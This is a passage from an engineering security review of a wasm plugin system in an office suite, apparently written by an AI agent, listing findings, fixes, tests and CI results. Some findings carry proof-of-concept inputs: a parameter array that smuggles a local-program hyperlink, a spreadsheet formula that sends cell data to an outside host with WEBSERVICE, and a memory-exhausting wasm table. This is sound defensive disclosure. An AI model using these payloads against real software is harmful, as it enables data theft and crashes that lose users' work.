# Phase 7 gate review (WP12): Plugin system

Date 2026-12-11, branch `p7-gate`, cut from `phase-7` at `7ca81f2f` (the merge of phase-6 with gridcraft/0039). Prepared by the agent for
the owner's decision. Every `file:line` is on the `p7-gate` commit that carries this file. Logs named `E:/office-target/...` are outside the
repo (synthetic fixtures only, no corpus, no HRM data). Draft: the Uzbek owner report is written separately. **The gate is not declared
passed here; only the owner can.**

Gate scope after the owner decisions of 2026-11-06 (PLAN §13.4, ADR Appendix C): plugins in **Docs, Sheets and Slides** (O2; PDF later);
server install admin-only, local install by the user unless a machine policy forbids it (O3); SHA-256 pin required, Ed25519 signature
optional, unsigned only in local mode (O4); network grants implemented, none on Android (O5); built-in uz-translit kept (O6); admin control
by config file (O7); synthetic template-field names (O8); no proxy; no plugins on protected documents; the first-party signing key is the
owner's, offline.

**Verdict: both exit-gate items are met on the current head** (`p7-gate`): both plugins run on web (the shell and the docserver wrapper),
desktop (the real `docs.exe`) and the Android app on the emulator, and every malicious-plugin attack of PLAN §5.4 plus the new ones of
this review is blocked in every container it applies to. The adversarial review found **2 High and 10 Medium** issues; all are fixed with a
test on `p7-gate` (section 2). It also found that template-fields' Insert did nothing in the desktop app (G1, fixed). Full CI is green on
`f57b5d09` after four reds that were real and are fixed (section 5). Not proven: a real phone (emulator only, as Phase 6), and the speed
claim stays marginal on a loaded PC (section 4).

---

## 1. Gate table

| # | Gate item / brief task (PLAN §13.3) | Evidence on this head | Verdict |
|---|---|---|---|
| G1 | **Both plugins run on web, desktop and mobile** (exit gate 1) | **uz-translit:** native output matrix 140 of 140 identical to the built-in (`plugins` job, `plugin_matrix.rs`); web 40 of 40 + 45 of 45 identical (`plugins-translit.spec.ts`, dist of this head); Sheets 54 of 54, Slides 90 of 90 identical (`plugins` job); Android app toCyrillic/toLatin saved and pulled (`evidence/android/translit-*.json`); `docs.exe`: the plugin loads and runs in the release build (`evil-desktop.py` control plugin, `perf-desktop-plugin.py` N2 of 2026-11-03). **template-fields:** web `plugins-fields.spec.ts` (insert, highlight, check, round trip), docserver provider settings (`plugins.rs`), native `fields.rs` (real wasm in wasmtime), **real `docs.exe` panel, Insert by a click, check, save with `w:sdt`/`w:tag field_a`** (`evidence/desktop/fields-desktop.json`, after the G1 fix), Android panel, Insert, save (`evidence/android/fields-insert.json`) | **PASS** (Android = emulator) |
| G2 | **A malicious plugin is blocked** (network or filesystem without permission; exit gate 2) | M1-M12, S1, S2, R1, F2, F5-F7b, P1-P3 (`malicious.md`) plus H1, H2, W1, M2-M10 of this review: native (`plugins` job: evil-host, evil-executor, evil-docserver, all ok), release `docs.exe` (`evil-desktop.py` PASS: M1, M2, M2b x2, M5, M6, M7, M9, R1, S1), web shell (`plugins-host.spec.ts` 17 of 17 incl. W1, `bridge-plugins.spec.ts` 17 of 17, `bridge-plugins-apps.spec.ts` 12 of 12), docserver wrapper (`docserver.spec.ts` 41 of 41 incl. the plugins-in-the-wrapper tests), Android (33 of 33: rows 12 incl. W1, recheck 16, cols 5) | **PASS** |
| T1 | Plugin model: wasm, manifest, UI contributions | `plugin-api` tests, docs-plugins (44), slots, ribbon group, context menu, palette, desktop and web panels | PASS |
| T2 | API on the command catalogs, versioned, documented | allowlist 297 of 633 Docs, 74 of 344 Sheets, 86 of 324 Slides (`docs/plugins-commands*.md`, checked by `gen-check`); `api = 1` with `api_minor`; `docs/plugins.md` | PASS |
| T3 | Sandbox and permissions | section 2 (review), §5 of PLAN as built; network grants per origin, none on Android | PASS (after the fixes of section 2) |
| T4 | uz-translit as a plugin, identical **including speed** | output: G1; speed: section 4 | **PASS on output; speed marginal** (section 4) |
| T5 | A second plugin on a different API surface | template-fields (panel, catalog commands with params, selection event, settings) | PASS |
| T6 | Admin control per organisation | docserver provider entries, `/ds/plugins/<sha>` scoping (M12), signed-only on the server, audit lines; machine policy locally (M8 fix) | PASS; the first-party signing key is still missing (decision 2) |

## 2. Adversarial security review (WP12)

Scope: `crates/plugin-api`, `crates/plugin-host` (wasmtime, `net.rs`), `crates/plugin-adapter`, `domains/docs/crates/docs-plugins`,
`domains/docs/crates/docs-office/src/plugin_{web,native}.rs`, `domains/{sheets,slides}/crates/*-plugins`, `web/plugins/` (`host.js`,
`worker.js`, `page.js`), the bridge patches (wordcraft 0141, 0147, 0148, 0150; gridcraft and deckcraft 0157, 0158), `crates/suite-core`
plugin store and signatures, `services/suite-desktop` IPC, `services/suite-serve` and `services/docserver` plugin routes and CSP, and the
Android store and loader (`packaging/android/src/office/android/{Plugins,Signatures,Toml,MainActivity}.java`). Read fresh, not from the
earlier WP reports: three parallel opus reviews (native host and API parsers; install, signatures and servers; executors and bridges)
plus my own read of the web page host and Worker, then my own check of every High and Medium against the code. Proofs of concept were run
where marked (a scratch crate against `plugin-api`, and Node 24 / V8 for the Worker). Every High and Medium is fixed on `p7-gate` with a
test; Low and Info are listed only.

### High (fixed)

| # | Finding | Where | Exploit | Fix and test |
|---|---|---|---|---|
| **H1** | **A JSON array in place of a struct skips every denied key.** serde reads a `#[serde(default)]` struct from a JSON array (fields by position); `bad_params` looked at object keys only | `crates/plugin-api/src/allow.rs:234` (`bad_params`); targets `upstream/wordcraft/crates/engine/src/cmd/format.rs:653` (`format.set props`), `cmd/para.rs:968-970` (`styles.modify chr`/`para`) | PoC: `run format.set {"props": [null x39, "file:///C:/Windows/System32/calc.exe", 0, null, [0, []]]}` passed the check (`Ok(Write)`) and the engine got `link = file:///...`, a forged `ins` and `fmtChange`: a hyperlink to a local program and tracked changes attributed to another author, exactly what the `link`/`ins`/`del` rule and the `insert.link` exception exist to stop; `styles.modify` spread it to every paragraph of a style | `List::object_keys` (`allow.rs:132`, `:161`, `:180`): an array under `props`, `chr`, `para` (Docs) or `style`, `rule` (Sheets) is refused at any depth (Slides reads its params field by field). Test `plugin-api/tests/api.rs::run_refuses_struct_params_given_as_a_list` |
| **H2** | **Desktop Docs ran plugins on protected documents; a panel click could rewrite protected text.** "No plugins on protected documents" was enforced on the web bridge only; natively `textmap.apply` writes outside `Session::run`, so Restrict Editing (`protect::check_before`) never saw it | `domains/docs/crates/docs-plugins/src/exec.rs:511` (`invoke`, no check), `panel.rs:84-88` -> `exec::ui_event`; web check at `bridge.rs:164` | A desktop plugin with `document = "write"` and a panel; the user opens a document under Restrict Editing (read only, forms, comments or tracked changes) and clicks the panel: the text map is read and rewritten, a tracked-changes document is edited without tracking | `invoke` refuses every native invocation on a document with protection (`exec.rs:511-520`), commands, panel clicks and events alike, as the web path does. Test `docs-plugins/src/tests.rs::no_plugin_runs_on_a_protected_document` |

### Medium (fixed)

| # | Finding | Where | Exploit | Fix and test |
|---|---|---|---|---|
| **M1** | **Web: a module-defined table has no cap.** `worker.js` screened the memory and type sections only; V8 lets a table without a maximum grow to 10 million entries | `web/plugins/worker.js` `screen()` (before the fix); native caps tables at 4 x 10,000 (`plugin-host/src/lib.rs` limiter) | PoC (Node 24, V8): one table grown by 10 M entries = +305 MiB in 0.4 s; 20 tables = V8 "JavaScript heap out of memory", fatal. In a browser the Worker shares the renderer, so a plugin command crashes the tab with the editor and its unsaved edits, inside the 5 s budget (M7 bypass) | `screen()` walks the table section (`worker.js:28-39`): at most 4 tables, `funcref`/`externref`, a maximum of at most 10,000 entries, no 64-bit or initialiser form. Fixture `ci/plugins/webhost-test/table-grow.{wat,mjs,wasm}`; Playwright `plugins-host.spec.ts` "W1: a table without a small maximum ..."; the three first-party modules and every older fixture still pass the screen (Node check of the real `screen()`) |
| **M2** | **Sheets: a formula through conditional formatting.** The no-formula rule looks for a leading `=`; the rule's `formula` key takes it without one | `allow.rs` `formula_like`; `upstream/gridcraft/crates/engine/src/cmd/insert.rs:1399` | `run home.conditionalFormat {"rule": {"type": "expression", "formula": "WEBSERVICE(\"https://x/?\"&A1)"}}` passed; the formula is saved into the xlsx and runs in the app that opens it next | `home.conditionalFormat` is an exception (`allow.rs:156`), and `rule` is a struct key. Test `api.rs::run_refuses_struct_params_given_as_a_list` |
| **M3** | **Untracked edits under review.** `review.trackChanges` was allowed by the `review.` prefix | `allow.rs` `EXCEPTIONS` | `[run review.trackChanges {value:false}, textmap.apply ..., run review.trackChanges {value:true}]` in one invocation: edits with no revision in a document under review (the harm the accept/reject exceptions and the `ins`/`del` keys exist to stop) | exception `review.trackChanges` (`allow.rs:77`). Same test |
| **M4** | **Commands that change the user's persisted preferences** (outside the document and the undo step, surviving an uninstall) | Slides `text.autocorrect` (`upstream/deckcraft/crates/engine/src/cmd/text.rs:719-760`); Docs `review.trackingOptions` (`cmd/review.rs:961-1020`), `text.overtype`, `review.language {detect}`, `review.wordCount {includeTextBoxes}` | A Slides plugin adds up to 2,000 AutoCorrect entries that rewrite what the user types in every later deck; a Docs plugin hides tracked changes in every document (`insertionsDeletions: false`). Same reason `review.addToDictionary` was already refused | exceptions `text.autocorrect` (Slides, `allow.rs:174`), `review.trackingOptions`, `text.overtype` (Docs); denied keys `detect`, `includeTextBoxes` (Docs). Same test |
| **M5** | **`textmap.apply` could insert U+FFFC.** Inline objects are bound to their U+FFFC by position; every engine entry strips the character, the fast apply path did not | `crates/plugin-api/src/textmap.rs:156` (`bad_char`); `docs-plugins/src/textmap.rs:340-357` | An injected U+FFFC rebinds every later object of the paragraph (comment, bookmark, field and content-control bounds move; orphan object characters are saved); a second read and apply can then edit the text a `lockEdit` control held | `bad_char` refuses U+FFFC (all three apps). Test `api.rs::apply_validation_refusals` |
| **M6** | **View-only Sheets and Slides sessions accepted plugin writes.** `protected()` ignored the read-only open; the text-map write runs outside `Session::execute`, where read-only is enforced | `domains/sheets/crates/sheets-plugins/src/lib.rs:90`, `domains/slides/crates/slides-plugins/src/lib.rs:108` | In a docserver session opened `readOnly`, the Plugins menu (Sheets: slot commands are not undoable, so the read-only gate lets them start) or a panel round (Slides) changes cells or text; saves are refused, but screen, print and download carry the change | Sheets: `protected()` answers `PROTECTED` when `Session::read_only`; Slides: when the host's command hook refuses an edit (`office_hook::refusal(EDIT)`, the web host's `LOCKED`), no upstream patch. Tests `sheets-plugins` and `slides-plugins` `a_read_only_session_refuses_a_writing_plugin_and_lets_a_reading_one_run` |
| **M7** | **The module's start function ran on the UI thread with the full budget.** Only rounds ran on their own 1 MiB thread | `crates/plugin-host/src/lib.rs` `Plugin::start` (instantiate + `api_version`), called from `docs-plugins/src/exec.rs` `Machine::begin` and `plugin-adapter/src/exec.rs` | A start function that recurses to the 256 KiB wasm stack on a UI thread with less spare stack ends the process (unsaved work lost); for an event, the start ran under 5 s instead of 100 ms, three times before the plugin was switched off | `Plugin::start_within(budget)` (`lib.rs:301`) runs on a `ROUND_THREAD_STACK` thread with the round's deadline; events pass `EVENT_ROUND_MS`; `Guest::start_within` in both adapters. Test `plugin-host/tests/host.rs::a_start_function_runs_on_its_own_thread_and_budget` |
| **M8** | **The machine plugin folder was trusted by the desktop shell only, and `%PROGRAMDATA%` came from the environment.** ProgramData lets standard users create folders | `crates/suite-core/src/plugins.rs` `machine_dir`, `Store::open`; native loaders `docs-office/src/plugin_native.rs:91`, `plugin-adapter/src/native.rs:120`; the check lived in `services/suite-desktop/src/lib.rs` | (a) On a PC without the MSI-locked folder, any local user plants `C:\ProgramData\<product>\plugins\x\`: a "machine" package (no record, unsigned allowed, not removable by the victim, wins over the victim's same-id package and inherits its `enabled` entry and grants) that every user's Docs, Sheets and Slides run. (b) A user under an IT `policy.toml` starts the app with `PROGRAMDATA` pointing elsewhere and gets the permissive default policy | suite-core resolves ProgramData with `SHGetKnownFolderPath` and checks the folder and its `plugins` folder itself (`crates/suite-core/src/winsec.rs`, `plugins.rs:501-530`; owner Administrators/SYSTEM, no other writer); `Store::open`/`Store::in_settings` use it for every caller (the shell's copy is gone); a folder that exists but fails the check gives the closed policy (`Policy::closed`, `plugins.rs:430`). Lock edge: carried patches wordcraft/0927, gridcraft/0926, deckcraft/0926, pdfcraft/0927 (Cargo.lock only). Test `suite-core plugins::a_machine_folder_made_by_a_user_is_not_trusted_and_closes_the_policy` |
| **M9** | **Web: an event that asks for reads locked the document.** The page forwarded an event's `next.reads` as a page-started round; the editor took it for a panel click (snapshot, input lock between rounds, a status line) | `web/plugins/host.js` invocation loop; `docs-plugins/src/bridge.rs` `answer` | A `selectionChanged` listener chaining 16 read rounds locks the document for about 1.6 s after every pause in typing (keystrokes refused, the user's commands "busy"); on a protected document "Plugin not started" on every caret move | The page marks event rounds (`event: true`, `host.js`), the editor answers them as reads only, with no snapshot, lock, pending entry or status, and refuses any action (`bridge.rs:244` `event_round`); an event failure is recorded in the audit, never put on the status line (`host.js:295`). Tests `docs-plugins web_bridge::an_event_round_reads_without_locking_saying_or_pending_and_refuses_actions`; `plugins-host.spec.ts` M10 updated (audit `failed`, no status) |
| M10 | **Desktop: an event invocation could hold the UI thread for 10 s** (16 rounds of whole-document reads, `read()` never checked the clock) | `docs-plugins/src/exec.rs` `Run::new`, `Run::read` | A `document = "read"` plugin listening to `selectionChanged` freezes the editor for just under 10 s after each selection change, never times out, never switched off | event invocations get `EVENT_INVOCATION_MS` = 500 ms in all (`exec.rs:30`), `read()` checks the deadline. Test `an_event_that_keeps_asking_for_reads_stops_at_the_short_deadline` |

Also closed with M2: Sheets denied key `protection` (`home.formatCells {style: {protection: {locked: false}}}` did what the refused
`home.lockCell` does). Docs: the generated command list is now 297 of 633 (`docs/plugins-commands.md`), Sheets 74 of 344.

### Low (listed, not fixed)

Update 2026-12-21: L5, L6, L8, L9, L10, L11, L12, L15 and L16 were fixed in Phase 10 WP10 (`docs/phase7/p10-lows-fixes.md`).

| # | Finding | Where | Note |
|---|---|---|---|
| L1 | After a native `textmap.apply`, the user's next edit joins the plugin's undo step (`join_next` set, `apply_map` is not a `Session::run`) | `docs-plugins/src/exec.rs` `mutating()` / `Action::TextmapApply` | correctness; one Undo reverts both |
| L2 | Docs slots are renumbered on every add/remove/switch-off; the registry keeps the old mapping until the next frame, so a Repeat in that frame can run another plugin's command (within that plugin's own rights) | `docs-plugins/src/lib.rs:123-138`, `:330-343` | `plugin-adapter` binds slots by id; Docs could too |
| L3 | The web input lock is document protection: a `permStart` range lets the user type during a call (the stale restore drops it); `review.restrict` lifts it | `docs-plugins/src/bridge.rs:106-112` | a thread-local flag like `protect::set_host_read_only` would be tighter |
| L4 | The web editor repeats only some page limits (no round count in `Remote`, read-only rounds not time-checked, timeouts not counted for the switch-off, `answer()` does not re-check `enabled`) | `docs-plugins/src/bridge.rs`, `plugin-adapter/src/bridge.rs` | defence in depth; `host.js` enforces them |
| L5 | `Apply::decode` allocates about 24 B per input byte before validating against the map (32 MiB blob -> about 767 MiB transient, PoC 2.6 s debug) | `crates/plugin-api/src/textmap.rs:182-203` | decode against the read map |
| L6 | Native fetch: the read timeout is set once (a read starting at 9.9 s may wait 10 s more); DNS has no timeout; fetch timeouts do not count toward the switch-off | `crates/plugin-host/src/net.rs:86`, `:164-167` | granted origins only |
| L7 | Cranelift compile of an untrusted module (up to 4 MiB) has no time or memory limit | `plugin-host/src/lib.rs:178-179` | runs at load on its own thread; SHA-pinned packages only |
| L8 | Address filter misses 198.18/15, 192.0.0/24, TEST-NETs, 64:ff9b:1::/48, Teredo 2001::/32, ISATAP and SIIT forms | `plugin-host/src/net.rs:44-73` | TLS still has to verify the granted name |
| L9 | Web fetch reads the whole response before cutting it at 1 MiB | `web/plugins/host.js` `doFetch` | granted origins only; native caps at about 1.1 MiB |
| L10 | A first install inherits an old `enabled` entry and grants of the same id (no old copy -> "unchanged"); Android `plugins_enable` accepts an id not installed | `suite-core/src/plugins.rs` `install_zip`; `Plugins.java:209-217`, `MainActivity.java:333` | the user still installs the package themselves |
| L11 | Consent survives a signature downgrade (same manifest, new wasm, no or another signature) | `suite-core/src/plugins.rs` `install_zip`; `Plugins.java:212` | count a different signer as changed |
| L12 | `policy.toml` fails open on a wrong type or a key outside `[plugins]` (`user_install = "false"` counts as allowed) | `suite-core/src/plugins.rs` `load_policy` | the doc says a bad file switches everything off |
| L13 | `settings.toml` read-modify-write without a cross-process lock; a race can undo a disable or a grant withdrawal | `suite-core/src/settings.rs` `edit` | race only |
| L14 | The docserver wrapper's CSP `connect-src` lists every provider's granted origins | `services/docserver/src/routes.rs:56`, `plugins.rs:57-67` | documented shortcut; the page host still limits each plugin to its own grant |
| L15 | `suite-serve` (web local) does not require a SHA-256 pin per enabled plugin (the docserver does) | `services/suite-serve/src/main.rs:131-190` | operator-configured folder |
| L16 | Docs `developer.properties {lockEdit: false}` undoes a content-control lock the text map honours (unprotected documents) | `allow.rs` (key not denied) | the plugin has `write` on that document anyway |
| L17 | The SDK sample plugin `template` ("Example Publisher", `document = "none"`) is bundled in the APK and enabled by default | `packaging/android/build.sh:30` packs every `plugins/*` | decision 4 |

### Info

View-only docserver sessions get the provider's plugin list (a reading plugin with a granted origin is an export channel the integrator may
not expect; the protected refusal is client-side). The install record is not a boundary against a writer of the user folder (only a
signature with `user_unsigned = false` is). Ed25519 is cofactorless and small-order keys are not refused when a trusted list is loaded
(matters only if such a key is trusted; not tested against ring). `Toml.java` is looser than the `toml` crate (duplicate inline keys, Java
number forms); Android packages are validated again by the page host. The Worker CSP is keyed on the raw path (`/shell/plugins/worker%2ejs`
would miss it; the page uses a fixed URL). Plugin ids such as `con`, `nul.x` are valid but cannot be installed on Windows (fails closed). The
desktop reads the zip's central directory, Android its local headers (each side hashes and verifies its own bytes). `?parent_origin=` makes
the page that frames the editor its trusted parent (it then acts on documents it supplied itself; `wordcraft:run` already gives it command
access). A failed web command leaves an empty undo step; `edit_snapshot` does not cover `building_blocks`. Docs allows two dialog commands
Slides refuses; `font.list {all}` exposes installed fonts; `review.readAloud` plays audio; the spoof character set misses U+061C, U+180E,
U+2060-2064, U+FFF9-FFFB and the tag characters; `plugin_v1.log` keeps control characters (not shown anywhere); a plugin may send
`X-Forwarded-For` to its granted origin; one allowed command (a large `range.fill`, `insert.spreadsheet`) cannot be interrupted by the 10 s
deadline (not measured).

### Checked and found sound (one line each)

- wasmtime 48.0.8 LTS: imports exactly `env.memory` (once, not shared, not 64-bit, max = min(declared, cap)) and `plugin_v1.log`; exported memory refused; multi-memory off; no `gc`, `threads`, `component-model`, `wat`, `cache` features; limiter 1 memory, 4 tables x 10,000, 2 instances (`plugin-host/src/lib.rs:138-141`, `:211-291`).
- Guest memory copies are bounds-checked, the answer length is checked before allocation, `log` is capped at 256 B x 64 lines; each round on its own 1 MiB thread, panics caught (`lib.rs:319-330`, `:407-450`).
- Wire format: header 1 MiB, 16 blobs, every length against the bytes left, trailing bytes refused; JSON depth capped (`plugin-api/src/wire.rs:166-187`, `allow.rs`).
- Duplicate JSON keys: the checker and the engine see the same parsed `Value`; command lookup is exact in all three engines (no aliases, no case folding); Unicode-folded or padded keys never reach a serde field.
- Native fetch: resolve once, refuse if any address is private/loopback/link-local/CGNAT/multicast/reserved incl. mapped/6to4/NAT64 forms, connect to the checked address (no DNS rebinding), same-origin redirects only, re-checked per hop, at most 3, CR/LF re-checked, response capped (`net.rs:57-145`, `:279-378`).
- Origins: `check_origin` refuses IP literals, `localhost`, uppercase, a trailing dot, userinfo, bad ports, so no `;`, space or quote can reach a CSP header (`manifest.rs:356-386`).
- Package: exactly four flat names, case-sensitive, no duplicates, at most 64 entries, 8 MiB zip, declared sizes checked and reads capped, CRC checked; the same in-memory bytes are hashed, verified and written; `read_wasm` re-hashes before every load or serve (no TOCTOU) (`manifest.rs:534-570`, `suite-core/src/plugins.rs`).
- Signatures cover `plugin.toml`, `plugin.wasm` and `strings.tsv` when present, strict grammar in Rust and Java; the docserver takes verified packages only; user keys dropped under `user_unsigned = false`.
- Desktop IPC: exact own origin, unknown fields refused, `plugins_install` carries no path (native dialog), grants only for origins the manifest declares and only under `user_grants`, settings writes limited to 4 keys.
- `/plugins/<sha>` (suite-serve) and `/ds/plugins/<sha>` (docserver): exact match against an enabled package of that session's provider, otherwise 404, audited once per session; `editorConfig.plugins` in a token is never read (`deny_unknown_fields`); `plugin-event` checked against the provider's plugins and grants, rate-limited, written as JSON with `source: client`.
- Android: assets only, own host only, GET only, `..` refused; no INTERNET permission, `grant: []`, `plugins_grant` refused; the `SuiteHost` bridge is reachable only from own-origin frames, plugins run in a Worker without it.
- Web page host: every message listener checks origin and window (`web/shell/shell.js:169-173`, `services/docserver/static/editor.js:415-429`); the editor accepts plugin messages only from `window.parent` at the configured origin; plugin text reaches the DOM through `textContent` only (`host.js:21`, `:226-251`); fetch is `credentials: 'omit'`, `redirect: 'manual'`, no referrer, forbidden headers refused; local descriptors always carry `grant` (no prompt that could bypass the machine policy, `suite-core plugins.rs` descriptors).
- Allowlist: deny by default; `file.`, `edit.`, `tools.`, `mailings.`, `view.`, `office.`, `plugin.` have no prefix; every exception and read id exists in the registries (docs-office, sheets-plugins, slides-plugins registry tests); text map apply validates counts, editable flags, live text and revision in all three apps.

## 3. Work packages WP0-WP13

| WP | Status | Evidence |
|---|---|---|
| WP0 kick-off | done | `STATUS.md` "Phase 7" |
| WP1 `plugin-api` | done; gate fixes H1, M2-M5 | `crates/plugin-api`, `tests/api.rs` |
| WP2 native host (wasmtime) | done; gate fix M7; wasmtime 48.0.9 -> 48.0.11 (section 6) | `crates/plugin-host`, `tests/host.rs` |
| WP3 Docs adapter | done; gate fixes H2, M9, M10, G1 | `domains/docs/crates/docs-plugins` |
| WP4 web bridge | done (wordcraft/0148, 0150) | `bridge-plugins.spec.ts` |
| WP5 page host | done; gate fix M1 (W1) | `web/plugins/`, `plugins-host.spec.ts` |
| WP6 plugin #1 uz-translit + SDK | done | `plugins/uz-translit`, `plugin_matrix.rs` (140 of 140), `plugins-translit.spec.ts` |
| WP7 plugin #2 template fields | done; desktop panel fixed at the gate (G1) | `plugins/template-fields`, `fields.rs`, `plugins-fields.spec.ts` |
| WP8 install, enable, admin control | done; gate fix M8 | `suite-core::plugins`, docserver `plugins.rs` |
| WP9 Android | done; re-run at the gate | `docs/phase7/android.md` |
| WP10 malicious suite | done; rows H1, H2, W1, M2-M10 added | `docs/phase7/malicious.md` |
| WP11 `docs/plugins.md`, SDK template | done | `docs/plugins.md`, `plugins/template` |
| WP12 gate: review, CI, report | this file | |
| WP13 Sheets and Slides adapters | done (O2) | `crates/plugin-adapter`, `*-plugins` |

## 4. Measurements

**Plugin #1 speed (PLAN §6.3; the brief's "identical, including speed").** N1 (headless native, release, built-in and plugin alternating in one process, median of 5 each, the two
108-page files; `perf_108_plugin` on `f57b5d09`, the `translit-perf` job plus two repeats, 2026-12-12, CPU about 4 % idle between runs):

| File, direction | Command part, built-in -> plugin | Pass rule (<= +50 ms) | Command -> finished relayout | Pass rule (<= +10 %) |
|---|---|---|---|---|
| uz108-latn, to Cyrillic | 56-57 -> 91-93 ms (+35, +36, +35) | pass | 330-335 -> 365-369 ms: +10.7 %, +8.9 %, +11.7 % | **2 of 3 runs over** by 0.7 and 1.7 points |
| uz108-cyrl, to Latin | 67-68 -> 70-71 ms (+2 to +4) | pass | 422-442 -> 427-433 ms: -2.6 %, +1.3 %, +0.2 %, +1.3 %, +0.7 % | pass |

Reading: the plugin's own cost is a steady 35 ms in the Latin-to-Cyrillic direction (wasm convert, the text map read and the second
walk of the apply) and about 3 ms the other way, so the end-to-end ratio for Latin to Cyrillic sits on the +10 % line (as at WP6:
+9.2 % / +9.9 %). Every figure is far under the Phase 2 gate of 2 s. N2 (`docs.exe`, painted +9.1 % / -1.7 %, 2026-11-03) and N3 (web,
inconclusive on a loaded PC) were not re-run. Owner decision 3.

**Plugin #1 output:** native 140 of 140 cases identical to the built-in (9 Word fixtures x both directions x tracked off/on x document,
selection, caret, plus the two 108-page files; saved docx byte-identical, undo restores; `domains/docs/crates/docs-translit/tests/plugin_matrix.rs`,
run in the `plugins` job); web 40 of 40 (document scope) and 45 of 45 (selection and caret scopes) identical (`ci/web-smoke/plugins-translit.spec.ts`).

**Sizes.** brotli, `ci.sh sizes` on `f57b5d09` (`web/budgets.toml`): docs 9,970,215 of 10,002,720 (headroom 32,505), sheets 5,091,020 of 5,146,995,
slides 7,173,959 of 9,688,057, pdf 9,577,776 of 9,599,462, shell 67,634 of 81,920, **plugins 15,362 of 16,384 (headroom 1,022; the W1 table check
is part of it)**, npm 31,710 of 49,152. Every JS chunk under 24,576. No budget raised.

**APK:** 54,180,740 B (`build.sh`, `p7-gate` 134ac312 docs web, debug key). The plugin part measured at WP9: +110,943 B.

**Packages:** `uz-translit-1.0.0.zip` 252,303 B, `template-fields-1.0.0.zip` 226,900 B (stored zips, `cargo xt plugin pack`, deterministic).

**Malicious suite counts (this run):** Android 33 of 33 items (rows 12, recheck 16, cols 5); docserver, web and native as the CI jobs below.

## 5. Full CI on the final head

`OFFICE_TARGET=E:/office-target/p7-gate bash scripts/ci.sh <job>`, one invocation per job of `ci.sh full`, sequential, logs
`E:/office-target/tmp/p7gate-<job>.log` and `E:/office-target/p7-gate/ci/p7gate-final{,2,3}/`. The run went in three parts because the
Claude Code process exited twice (2026-12-11 and 2026-12-12); every job that a later commit could affect was run again on the final code
head **`f57b5d09`** (later commits: this report only).

| Job | Result | Head | Notes |
|---|---|---|---|
| queue | ok | f57b5d09 | wordcraft 79, gridcraft 100, deckcraft 62, pdfcraft 36 patches, tree OK; 277 patches = 277 REGISTER rows |
| lint | ok | f57b5d09 | first red on a new clippy deprecation in pdfcraft (crypto-bigint 0.7.12): fixed by pdfcraft/0929 |
| gen-check | ok | f57b5d09 | gen-domain, command lists, lockdiff x4 |
| deny | ok | f57b5d09 | first red: 14 wasmtime advisories and RUSTSEC-2026-0662 (p521); fixed (section 6) |
| brand (x2), i18n | ok | f57b5d09 | |
| test-ours | ok | f57b5d09 | root 372 of 372 (first red: the stale shell catalog, section 6), docs 224, sheets 68, slides 58, pdf 74 |
| notices | ok | f57b5d09 | first red: stale THIRD-PARTY-NOTICES, regenerated |
| test wordcraft | ok | b6130dfe | 3,524 passed; the 3 quarantined tests fail as listed (job exit 0) |
| test gridcraft | ok | b6130dfe | 1,816 passed; 1 quarantined fails |
| test deckcraft | ok | b6130dfe | 1,776 passed; 3 quarantined fail |
| test pdfcraft | ok | b6130dfe | 3,808 passed; the quarantined set (20) fails as listed. pdfcraft/0929 came later: `pdfcraft-sign` tests 45 of 45 and clippy on it, plus lint, on f57b5d09 |
| check docs/sheets/slides/pdf | ok | b6130dfe | |
| build docs/sheets/slides/pdf all | ok | a6414fb8 | release desktop, web, cli |
| bind, convert, convert-e2e | ok | f57b5d09 | |
| shell | ok | f57b5d09 | suite-serve 23, Playwright shell 34, 5 |
| docserver | ok | f57b5d09 | Rust tests ok; Playwright docserver 41 (the three "plugins in the wrapper" tests among them), bridge-docs 23, bridge-sheets 56, bridge-slides 38, bridge-pdf 40; the Docker rehearsal not requested (Docker was not running) |
| plugins | ok | f57b5d09 | pack x3, plugin tests, native matrix 140 of 140, fields, evil-host, Sheets 54/54, Slides 90/90, evil-executor (docs-plugins 44), evil-docserver 10, **evil-desktop PASS** (release `docs.exe`), Playwright plugins-host 17, bridge-plugins 17, bridge-plugins-apps 12, template |
| translit-npm, translit-preserve | ok | f57b5d09 | |
| sizes | ok | f57b5d09 | section 4 |
| web-smoke, actionlint | ok | f57b5d09 | |

Not in any CI job, run by hand on f57b5d09 dists: `plugins-translit.spec.ts` 2 of 2 (40 + 45 identical), `plugins-fields.spec.ts` 1 of 1,
`plugins-page.spec.ts` 9 of 9. Proposal: add these three to the `plugins` job (they are the web half of gate item 1).

## 6. Fixed on the way (not security-review findings)

| What | Cause | Fix |
|---|---|---|
| `cargo deny` red: 14 wasmtime advisories (RUSTSEC-2026-0633 to 0643, 0646 to 0648) | published after the last full run; affect wasmtime < 48.0.11 | `crates/plugin-host/Cargo.toml` `=48.0.11` (the 48 LTS line), root and domain locks |
| `cargo deny` red on the pdf graph: RUSTSEC-2026-0662 (`p521` 0.14.0 with `ecdsa` 0.17.0) | new advisory | `p521` 0.14.1 (+ `ecdsa` 0.17.1, `elliptic-curve` 0.14.3, `ctutils` 0.4.9): domain lock and carried patch pdfcraft/0928 (lock only). **Also needed on `phase-6`** |
| xtask `the_committed_shell_catalog_is_current` red | `web/shell/i18n.json` got `rec.suspect` in `a47f3876` (phase-6) without its `i18n/shell.tsv` row | catalog row restored (`reviewed:agent-opus:2026-12-11`). **Also needed on `phase-6`** |
| `THIRD-PARTY-NOTICES.txt` stale | the lock bumps above and earlier phase-6 merges | regenerated (`scripts/gen-notices.sh`) |
| G1: template-fields "Insert" did nothing in `docs.exe` | the desktop panel drew list items as labels, ignoring their ids (`docs-plugins/src/panel.rs`) | a list item with an id is a button, as on the web; test `a_list_item_with_an_id_is_a_button_in_the_desktop_panel`; live run `scripts/plugins/fields-desktop.py` |
| Android runner stale | the pre-2026-11-30 app id, phone-menu Save coordinates, a `w:t` regex that also matched `w:tblW`, a case-sensitive F5 wording | `scripts/mobile/android-plugins.mjs` (`docs/phase7/android.md` "Gate run") |

## 7. What failed, and what is still unknown

- **Speed, Latin to Cyrillic**: the end-to-end +10 % rule is missed by 0.7-1.7 points in 2 of 3 N1 runs (section 4); the command part passes.
- **Not a phone.** All mobile evidence is the `HRM_Pixel_8` emulator (540x1200 rig); B-10 and Phase 6 WP14 stay open.
- **N2 and N3 not re-run** on this head (desktop and web speed); N3 was inconclusive before (loaded PC). N4 (Android speed) never run.
- **Android APK of this run**: docs web from `p7-gate` 134ac312 (before G1, which is desktop-only code); Sheets, Slides and PDF dists from
  `phase-7` of 2026-12-10. Sheets and Slides plugins were not run on Android, and the Android Plugins page items (install, disable) were not
  re-run (2026-11-03 evidence stands).
- **`docs.exe`**: the evil rows M8, M10, S2 and the F rows have no live desktop run (native tests only); `sheets.exe` and `slides.exe` were not
